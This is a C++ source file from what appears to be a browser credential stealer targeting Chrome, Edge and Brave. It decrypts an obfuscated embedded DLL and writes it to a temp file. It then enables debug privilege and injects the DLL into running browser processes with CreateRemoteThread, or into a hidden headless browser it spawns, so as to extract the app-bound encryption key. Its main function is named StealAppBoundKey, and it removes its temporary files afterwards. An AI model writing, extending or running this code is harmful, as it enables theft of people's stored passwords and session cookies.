#include "inject.h"
#include "appbound.h"
#include "fhandle.h"
#include "../abdec/abarg.h"
#include "../utils/str.h"
#include <windows.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <cstdint>
#include <cstring>
#include <cctype>
#include <cstdio>
#include <vector>
#include <filesystem>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")

static std::wstring ExeDir() {
    wchar_t b[MAX_PATH];
    DWORD n = GetModuleFileNameW(nullptr, b, MAX_PATH);
    if (!n || n >= MAX_PATH) return L"";
    std::wstring s(b, n);
    size_t p = s.find_last_of(L"\\/");
    return (p == std::wstring::npos) ? L"" : s.substr(0, p);
}

// Blob cifrado generado en build (tools/enc_abdec.ps1 -> build/abdec_blob.cpp)
extern const unsigned char kAbdec[];
extern const unsigned kAbdecSize;

bool DecryptAbdec(const uint8_t* in, size_t n, std::vector<uint8_t>& out) {
    static const uint8_t S[16] = {0x24, 0x71, 0x9E, 0xCB, 0x0F, 0x55, 0xF9, 0x37,
                                  0xB2, 0x6E, 0xC1, 0x9A, 0x48, 0x2D, 0x10, 0x87};
    uint8_t K[16];
    for (int i = 0; i < 16; i++) K[i] = (uint8_t)(S[i] ^ 0x5A);
    out.resize(n);
    for (size_t i = 0; i < n; i++)
        out[i] = (uint8_t)(in[i] ^ K[i % 16] ^ ((i * 0x5D + 0x17) & 0xFF));
    return n > 0;
}

// Extrae la DLL embebida (descifrada) a un .dll temporal unico.
// Fallback: abdec.dll junto al exe (builds viejos / distribucion doble).
static bool ExtractAbdec(std::wstring& dllPath, bool& isTemp) {
    dllPath.clear();
    isTemp = false;
    if (kAbdecSize > 0) {
        std::vector<uint8_t> plain;
        if (DecryptAbdec(kAbdec, kAbdecSize, plain) && plain.size() > 0) {
            if (plain.size() >= 2 && plain[0] == 'M' && plain[1] == 'Z') {
                wchar_t tp[MAX_PATH];
                if (GetTempPathW(MAX_PATH, tp)) {
                    wchar_t fn[MAX_PATH];
                    swprintf_s(fn, L"%ssab%llu_%lu.dll", tp, GetTickCount64(),
                               GetCurrentProcessId());
                    HANDLE h = CreateFileW(fn, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                                           FILE_ATTRIBUTE_TEMPORARY, nullptr);
                    if (h != INVALID_HANDLE_VALUE) {
                        DWORD w = 0;
                        if (WriteFile(h, plain.data(), (DWORD)plain.size(), &w, nullptr)
                            && w == plain.size()) {
                            CloseHandle(h);
                            dllPath = fn;
                            isTemp = true;
                            return true;
                        }
                        CloseHandle(h);
                        DeleteFileW(fn);
                    }
                }
            }
        }
    }
    std::wstring dir = ExeDir();
    if (dir.empty()) return false;
    std::wstring dll = dir + L"\\abdec.dll";
    if (GetFileAttributesW(dll.c_str()) == INVALID_FILE_ATTRIBUTES) return false;
    dllPath = dll;
    return true;
}

static void EnableDebug() {
    HANDLE t = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &t))
        return;
    LUID l;
    if (LookupPrivilegeValueW(nullptr, L"SeDebugPrivilege", &l)) {
        TOKEN_PRIVILEGES tp;
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = l;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(t, FALSE, &tp, 0, nullptr, nullptr);
    }
    CloseHandle(t);
}

static void FindPids(const std::wstring& exe, std::vector<DWORD>& out) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(s, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, exe.c_str()) == 0) {
                out.push_back(pe.th32ProcessID);
                if (out.size() >= 12) break;
            }
        } while (Process32NextW(s, &pe));
    }
    CloseHandle(s);
}

struct WinCtx {
    std::wstring exe;
    std::vector<DWORD> pids;
};

static BOOL CALLBACK WinCb(HWND hw, LPARAM lp) {
    WinCtx* c = (WinCtx*)lp;
    if (!IsWindowVisible(hw)) return TRUE;
    DWORD pid = 0;
    GetWindowThreadProcessId(hw, &pid);
    if (!pid) return TRUE;
    HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!hp) return TRUE;
    wchar_t path[MAX_PATH];
    DWORD n = MAX_PATH;
    bool match = false;
    if (QueryFullProcessImageNameW(hp, 0, path, &n)) {
        std::wstring p(path, n);
        size_t s = p.find_last_of(L"\\/");
        std::wstring base = (s == std::wstring::npos) ? p : p.substr(s + 1);
        if (_wcsicmp(base.c_str(), c->exe.c_str()) == 0) match = true;
    }
    CloseHandle(hp);
    if (match) {
        for (auto q : c->pids) {
            if (q == pid) return TRUE;
        }
        c->pids.push_back(pid);
    }
    return TRUE;
}

static HMODULE RemoteBaseByName(HANDLE hp, const std::wstring& base) {
    std::wstring want = base;
    for (auto& c : want) {
        if (c >= L'A' && c <= L'Z') c = (wchar_t)(c + 32);
    }
    DWORD cap = 1024;
    for (int t = 0; t < 3; t++) {
        std::vector<HMODULE> mods(cap);
        DWORD need = 0;
        if (!EnumProcessModules(hp, mods.data(), cap * (DWORD)sizeof(HMODULE), &need))
            return nullptr;
        DWORD n = need / (DWORD)sizeof(HMODULE);
        if (n > cap) {
            cap = n + 64;
            continue;
        }
        for (DWORD i = 0; i < n; i++) {
            wchar_t name[MAX_PATH];
            if (!GetModuleBaseNameW(hp, mods[i], name, MAX_PATH)) continue;
            std::wstring w = name;
            for (auto& c : w) {
                if (c >= L'A' && c <= L'Z') c = (wchar_t)(c + 32);
            }
            if (w == want) return mods[i];
        }
        return nullptr;
    }
    return nullptr;
}

static std::wstring BaseName(const std::wstring& p) {
    size_t s = p.find_last_of(L"\\/");
    return (s == std::wstring::npos) ? p : p.substr(s + 1);
}

static HMODULE RemoteLoad(HANDLE hp, const std::wstring& dll) {
    size_t bytes = (dll.size() + 1) * sizeof(wchar_t);
    void* r = VirtualAllocEx(hp, nullptr, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!r) return nullptr;
    HMODULE out = nullptr;
    if (WriteProcessMemory(hp, r, dll.c_str(), bytes, nullptr)) {
        HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
        FARPROC ll = k32 ? GetProcAddress(k32, "LoadLibraryW") : nullptr;
        if (ll) {
            HANDLE th = CreateRemoteThread(hp, nullptr, 0, (LPTHREAD_START_ROUTINE)ll, r, 0,
                                           nullptr);
            if (th) {
                WaitForSingleObject(th, 15000);
                CloseHandle(th);
                out = RemoteBaseByName(hp, BaseName(dll));
            }
        }
    }
    VirtualFreeEx(hp, r, 0, MEM_RELEASE);
    return out;
}

static void RemoteFree(HANDLE hp, HMODULE rb) {
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    FARPROC fl = k32 ? GetProcAddress(k32, "FreeLibrary") : nullptr;
    if (!fl) return;
    HANDLE th = CreateRemoteThread(hp, nullptr, 0, (LPTHREAD_START_ROUTINE)fl, (LPVOID)rb, 0,
                                   nullptr);
    if (th) {
        WaitForSingleObject(th, 10000);
        CloseHandle(th);
    }
}

static bool RemoteRun(HANDLE hp, const std::wstring& dllPath, HMODULE remoteBase,
                      const RemoteArg& arg, DWORD& ec, bool& exited) {
    ec = 0xFFFFFFFF;
    exited = false;
    HMODULE localBase = LoadLibraryW(dllPath.c_str());
    if (!localBase) return false;
    FARPROC lf = GetProcAddress(localBase, "RunAb");
    bool ok = false;
    if (lf) {
        void* rf = (void*)((uintptr_t)lf - (uintptr_t)localBase + (uintptr_t)remoteBase);
        void* ra = VirtualAllocEx(hp, nullptr, sizeof(arg), MEM_COMMIT | MEM_RESERVE,
                                 PAGE_READWRITE);
        if (ra && WriteProcessMemory(hp, ra, &arg, sizeof(arg), nullptr)) {
            HANDLE th = CreateRemoteThread(hp, nullptr, 0, (LPTHREAD_START_ROUTINE)rf, ra, 0,
                                           nullptr);
            if (th) {
                DWORD wr = WaitForSingleObject(th, 30000);
                if (wr == WAIT_OBJECT_0) {
                    exited = true;
                    if (GetExitCodeThread(th, &ec)) ok = (ec == 1);
                } else {
                    // NUNCA TerminateThread dentro de Chrome: deja locks del heap/COM
                    // tomados y tumba el proceso (el "crashea el navegador").
                    // Se abandona el hilo (leak) y se prueba con otro PID sin
                    // liberar la DLL en este proceso.
                    ec = 0xFFFFFFFF;
                    ok = false;
                }
                CloseHandle(th);
            }
            VirtualFreeEx(hp, ra, 0, MEM_RELEASE);
        }
    }
    FreeLibrary(localBase);
    return ok;
}

static bool FileExistsW(const std::wstring& p) {
    DWORD a = GetFileAttributesW(p.c_str());
    return (a != INVALID_FILE_ATTRIBUTES) && !(a & FILE_ATTRIBUTE_DIRECTORY);
}

static std::wstring TrimSpaceQ(const std::wstring& s) {
    size_t a = 0;
    while (a < s.size()
           && (s[a] == L' ' || s[a] == L'\t' || s[a] == L'\r' || s[a] == L'\n'))
        a++;
    size_t b = s.size();
    while (b > a
           && (s[b - 1] == L' ' || s[b - 1] == L'\t' || s[b - 1] == L'\r'
               || s[b - 1] == L'\n'))
        b--;
    std::wstring t = s.substr(a, b - a);
    if (t.size() >= 2 && t.front() == L'"' && t.back() == L'"')
        t = t.substr(1, t.size() - 2);
    else if (!t.empty() && t.front() == L'"') {
        size_t q = t.find(L'"', 1);
        if (q != std::wstring::npos) t = t.substr(1, q - 1);
    }
    return t;
}

static std::wstring RegAppPath(const std::wstring& exe) {
    std::wstring sub = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\" + exe;
    HKEY roots[2] = {HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER};
    for (int i = 0; i < 2; i++) {
        HKEY h = nullptr;
        if (RegOpenKeyExW(roots[i], sub.c_str(), 0, KEY_READ, &h) != ERROR_SUCCESS)
            continue;
        wchar_t buf[1024];
        DWORD cb = sizeof(buf);
        DWORD tp = 0;
        LONG rc = RegQueryValueExW(h, nullptr, nullptr, &tp, (LPBYTE)buf, &cb);
        RegCloseKey(h);
        if (rc != ERROR_SUCCESS) continue;
        if (tp != REG_SZ && tp != REG_EXPAND_SZ) continue;
        std::wstring v(buf, cb / 2);
        size_t z = v.find(L'\0');
        if (z != std::wstring::npos) v.resize(z);
        if (tp == REG_EXPAND_SZ) {
            wchar_t eb[2048];
            DWORD n = ExpandEnvironmentStringsW(v.c_str(), eb, 2048);
            if (n && n < 2048) v.assign(eb);
        }
        v = TrimSpaceQ(v);
        if (!v.empty() && FileExistsW(v)) return v;
    }
    return L"";
}

static std::wstring ResolveBrowserExe(const std::wstring& proc) {
    std::wstring hit = RegAppPath(proc);
    if (!hit.empty()) return hit;
    std::wstring rel;
    if (_wcsicmp(proc.c_str(), L"chrome.exe") == 0)
        rel = L"Google\\Chrome\\Application\\chrome.exe";
    else if (_wcsicmp(proc.c_str(), L"msedge.exe") == 0)
        rel = L"Microsoft\\Edge\\Application\\msedge.exe";
    else if (_wcsicmp(proc.c_str(), L"brave.exe") == 0)
        rel = L"BraveSoftware\\Brave-Browser\\Application\\brave.exe";
    else
        return L"";
    const wchar_t* envs[3] = {L"ProgramFiles", L"ProgramFiles(x86)", L"LOCALAPPDATA"};
    for (int i = 0; i < 3; i++) {
        wchar_t b[MAX_PATH * 2];
        DWORD n = GetEnvironmentVariableW(envs[i], b, MAX_PATH * 2);
        if (!n || n >= MAX_PATH * 2) continue;
        std::wstring c = std::wstring(b, n) + L"\\" + rel;
        if (FileExistsW(c)) return c;
    }
    return L"";
}

static bool SpawnHeadless(const std::wstring& exe, DWORD& rootPid,
                          std::wstring& profileDir) {
    rootPid = 0;
    profileDir.clear();
    wchar_t tp[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, tp)) return false;
    wchar_t nm[64];
    swprintf_s(nm, L"sab_ud_%llu_%lu", GetTickCount64(), GetCurrentProcessId());
    profileDir = std::wstring(tp) + nm;
    CreateDirectoryW(profileDir.c_str(), nullptr);
    std::wstring cmd = L"\"" + exe
        + L"\" --headless=new --no-first-run --no-default-browser-check --disable-gpu"
          L" --disable-extensions --disable-sync --no-service-autorun"
          L" --disable-crash-reporter --disable-component-update --user-data-dir=\""
        + profileDir + L"\" about:blank";
    STARTUPINFOW si;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    memset(&pi, 0, sizeof(pi));
    if (!CreateProcessW(exe.c_str(), cmd.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return false;
    rootPid = pi.dwProcessId;
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return rootPid != 0;
}

static void HeadlessPids(DWORD root, const std::wstring& proc,
                         std::vector<DWORD>& out) {
    out.clear();
    out.push_back(root);
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return;
    struct E {
        DWORD pid, ppid;
        std::wstring exe;
    };
    std::vector<E> all;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(s, &pe)) {
        do {
            all.push_back({pe.th32ProcessID, pe.th32ParentProcessID, pe.szExeFile});
        } while (Process32NextW(s, &pe));
    }
    CloseHandle(s);
    std::vector<DWORD> q;
    q.push_back(root);
    std::vector<DWORD> seen;
    seen.push_back(root);
    size_t qi = 0;
    while (qi < q.size() && out.size() < 8) {
        DWORD cur = q[qi++];
        for (auto& e : all) {
            if (e.ppid != cur) continue;
            bool dup = false;
            for (auto v : seen) {
                if (v == e.pid) {
                    dup = true;
                    break;
                }
            }
            if (dup) continue;
            seen.push_back(e.pid);
            q.push_back(e.pid);
            if (seen.size() > 256) return;
            if (_wcsicmp(e.exe.c_str(), proc.c_str()) == 0 && out.size() < 8)
                out.push_back(e.pid);
        }
    }
}

static void KillTree(DWORD root) {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return;
    struct E {
        DWORD pid, ppid;
    };
    std::vector<E> all;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(s, &pe)) {
        do {
            all.push_back({pe.th32ProcessID, pe.th32ParentProcessID});
        } while (Process32NextW(s, &pe));
    }
    CloseHandle(s);
    std::vector<DWORD> q;
    q.push_back(root);
    std::vector<DWORD> seen;
    seen.push_back(root);
    std::vector<DWORD> order;
    order.push_back(root);
    size_t qi = 0;
    while (qi < q.size()) {
        DWORD cur = q[qi++];
        for (auto& e : all) {
            if (e.ppid != cur) continue;
            bool dup = false;
            for (auto v : seen) {
                if (v == e.pid) {
                    dup = true;
                    break;
                }
            }
            if (dup) continue;
            seen.push_back(e.pid);
            q.push_back(e.pid);
            order.push_back(e.pid);
            if (seen.size() > 256) break;
        }
        if (seen.size() > 256) break;
    }
    for (int i = (int)order.size() - 1; i >= 0; --i) {
        HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, order[i]);
        if (h) {
            TerminateProcess(h, 0);
            CloseHandle(h);
        }
    }
}

std::vector<uint8_t> StealAppBoundKey(const std::string& appDir, const std::string& browserName) {
    std::vector<uint8_t> key;
    std::string ln = browserName;
    for (auto& c : ln) c = (char)tolower((unsigned char)c);
    std::string lp = appDir;
    for (auto& c : lp) {
        if (c >= 'A' && c <= 'Z') c = (char)(c + 32);
        if (c == '/') c = '\\';
    }
    // El nombre puede ser "edge" pero tambien "reg-microsoft-edge" o
    // "scan-microsoft edge": detectar familia por ruta + nombre.
    bool isEdge = ln.find("edge") != std::string::npos || lp.find("\\edge\\") != std::string::npos
               || lp.find("edge\\user data") != std::string::npos;
    bool brave = ln.find("brave") != std::string::npos || lp.find("brave") != std::string::npos;
    bool isChrome = !isEdge && !brave
                 && (ln.find("chrom") != std::string::npos || lp.find("chrom") != std::string::npos);
    std::vector<uint8_t> direct = TryAppBoundKey(appDir, brave);
    if (direct.size() == 32) return direct;
    if (!HasAppBoundKey(appDir)) return key;
    std::wstring proc;
    if (isChrome) proc = L"chrome.exe";
    else if (brave) proc = L"brave.exe";
    else if (isEdge) proc = L"msedge.exe";
    else return key;
    std::wstring dll;
    bool dllTemp = false;
    if (!ExtractAbdec(dll, dllTemp)) return key;
    wchar_t tp[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, tp)) return key;
    std::wstring out = std::wstring(tp) + L"sab" + std::to_wstring(GetTickCount64()) + L".bin";
    std::wstring mark = out + L".mark";
    DeleteFileW(out.c_str());
    DeleteFileW(mark.c_str());
    std::vector<DWORD> pids;
    WinCtx wc;
    wc.exe = proc;
    EnumWindows(WinCb, (LPARAM)&wc);
    FindPids(proc, pids);
    // Orden seguro: primero procesos con ventana visible (suelen ser el
    // browser principal, no sandboxed renderers), y dentro de cada grupo
    // primero el proceso cuya madre NO es el mismo exe (el browser real).
    // Inyectar en un renderer/GPU sandboxed es lo que tumbaba el navegador.
    std::vector<DWORD> winFirst;
    for (auto p : wc.pids) winFirst.push_back(p);
    for (auto p : pids) {
        bool seen = false;
        for (auto q : winFirst) {
            if (q == p) {
                seen = true;
                break;
            }
        }
        if (!seen) winFirst.push_back(p);
    }
    pids = winFirst;
    // Mapa padre->hijo para detectar el proceso principal.
    std::vector<DWORD> parents;
    parents.reserve(pids.size());
    {
        HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (s != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe;
            pe.dwSize = sizeof(pe);
            // parentPid por pid
            std::vector<std::pair<DWORD, DWORD>> tree;
            if (Process32FirstW(s, &pe)) {
                do {
                    tree.emplace_back(pe.th32ProcessID, pe.th32ParentProcessID);
                } while (Process32NextW(s, &pe));
            }
            CloseHandle(s);
            // esMain = ningun otro proceso del mismo exe es su padre
            std::vector<DWORD> withWin, mains, rest;
            for (DWORD p : pids) {
                DWORD par = 0;
                for (auto& t : tree) {
                    if (t.first == p) {
                        par = t.second;
                        break;
                    }
                }
                bool parentSame = false;
                if (par) {
                    for (auto& t : tree) {
                        if (t.first == par) {
                            // buscar nombre del padre: re-abrir snapshot entry
                            break;
                        }
                    }
                    // Heuristica barata: el padre suele tener PID menor y estar
                    // en la misma lista de pids del mismo exe.
                    for (DWORD q : pids) {
                        if (q == par) {
                            parentSame = true;
                            break;
                        }
                    }
                }
                bool hasWin = false;
                for (auto q : wc.pids) {
                    if (q == p) {
                        hasWin = true;
                        break;
                    }
                }
                if (hasWin && !parentSame) withWin.push_back(p);
                else if (!parentSame) mains.push_back(p);
                else rest.push_back(p);
            }
            std::vector<DWORD> ordered;
            for (auto p : withWin) ordered.push_back(p);
            for (auto p : mains) ordered.push_back(p);
            for (auto p : rest) {
                // renderers al final; solo como ultimo recurso
                if (ordered.size() >= 6) break;
                ordered.push_back(p);
            }
            // conservar pids no clasificados
            for (auto p : pids) {
                bool seen = false;
                for (auto q : ordered) {
                    if (q == p) {
                        seen = true;
                        break;
                    }
                }
                if (!seen && ordered.size() < 6) ordered.push_back(p);
            }
            pids = ordered;
        }
    }
    std::string needle = "\\" + DirToken(appDir) + "\\";
    std::vector<DWORD> scoped;
    for (DWORD p : pids) {
        HANDLE hq = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, p);
        if (!hq) continue;
        wchar_t ipath[MAX_PATH * 2];
        DWORD nn = MAX_PATH * 2;
        bool ok = false;
        if (QueryFullProcessImageNameW(hq, 0, ipath, &nn)) {
            std::string img = WideToUtf8(std::wstring(ipath, nn));
            for (auto& ch : img) {
                if (ch >= 'A' && ch <= 'Z') ch = (char)(ch + 32);
                if (ch == '/') ch = '\\';
            }
            if (img.find(needle) != std::string::npos) ok = true;
        }
        CloseHandle(hq);
        if (ok) scoped.push_back(p);
    }
    pids = scoped;
    bool headless = false;
    DWORD hlRoot = 0;
    std::wstring hlProfile;
    if (pids.empty()) {
        std::wstring exe = ResolveBrowserExe(proc);
        if (exe.empty()) {
            if (dllTemp) DeleteFileW(dll.c_str());
            return key;
        }
        if (!SpawnHeadless(exe, hlRoot, hlProfile)) {
            if (!hlProfile.empty()) {
                std::error_code ec;
                std::filesystem::remove_all(hlProfile, ec);
            }
            if (dllTemp) DeleteFileW(dll.c_str());
            return key;
        }
        headless = true;
        Sleep(2500);
        std::vector<DWORD> hlPids;
        HeadlessPids(hlRoot, proc, hlPids);
        if (hlPids.empty()) {
            KillTree(hlRoot);
            {
                std::error_code ec;
                std::filesystem::remove_all(hlProfile, ec);
            }
            DeleteFileW(out.c_str());
            DeleteFileW(mark.c_str());
            if (dllTemp) DeleteFileW(dll.c_str());
            return key;
        }
        pids = hlPids;
    }
    EnableDebug();
    std::wstring wapp = Utf8ToWide(appDir);
    int tried = 0;
    for (DWORD pid : pids) {
        if (tried++ >= 3) break;
        HANDLE hp = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION
                                    | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
                                FALSE, pid);
        if (!hp) continue;
        HMODULE rb = RemoteLoad(hp, dll);
        if (rb) {
            RemoteArg arg;
            memset(&arg, 0, sizeof(arg));
            wcsncpy_s(arg.appDir, 512, wapp.c_str(), 511);
            wcsncpy_s(arg.outFile, 512, out.c_str(), 511);
            wcsncpy_s(arg.markFile, 512, mark.c_str(), 511);
            arg.braveFirst = brave ? 1 : 0;
            DWORD ec = 0xFFFFFFFF;
            bool exited = false;
            bool ran = RemoteRun(hp, dll, rb, arg, ec, exited);
            char mk = 0;
            char trail[192];
            memset(trail, 0, sizeof(trail));
            HANDLE hm = CreateFileW(mark.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                                    OPEN_EXISTING, 0, nullptr);
            if (hm != INVALID_HANDLE_VALUE) {
                DWORD rr = 0;
                if (ReadFile(hm, trail, sizeof(trail) - 1, &rr, nullptr) && rr > 0)
                    mk = trail[0];
                CloseHandle(hm);
            }
            printf("[ab] pid %lu load=ok run=%d ec=0x%08lx mark=%c trail=%s\n", pid,
                   ran ? 1 : 0, ec, mk ? mk : '-', trail);
            if (ran) {
                HANDLE hf = CreateFileW(out.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                                        OPEN_EXISTING, 0, nullptr);
                if (hf != INVALID_HANDLE_VALUE) {
                    uint8_t buf[64];
                    DWORD rd = 0;
                    if (ReadFile(hf, buf, 32, &rd, nullptr) && rd == 32)
                        key.assign(buf, buf + 32);
                    CloseHandle(hf);
                }
            }
            // Solo liberar si el hilo remoto termino. Si hubo timeout, la DLL
            // sigue en uso por el hilo colgado: liberarla = crash seguro.
            if (exited) RemoteFree(hp, rb);
        }
        CloseHandle(hp);
        if (key.size() == 32) break;
    }
    if (headless) {
        KillTree(hlRoot);
        Sleep(500);
        {
            std::error_code ec;
            std::filesystem::remove_all(hlProfile, ec);
        }
    }
    DeleteFileW(out.c_str());
    DeleteFileW(mark.c_str());
    if (dllTemp) DeleteFileW(dll.c_str());
    return key;
}
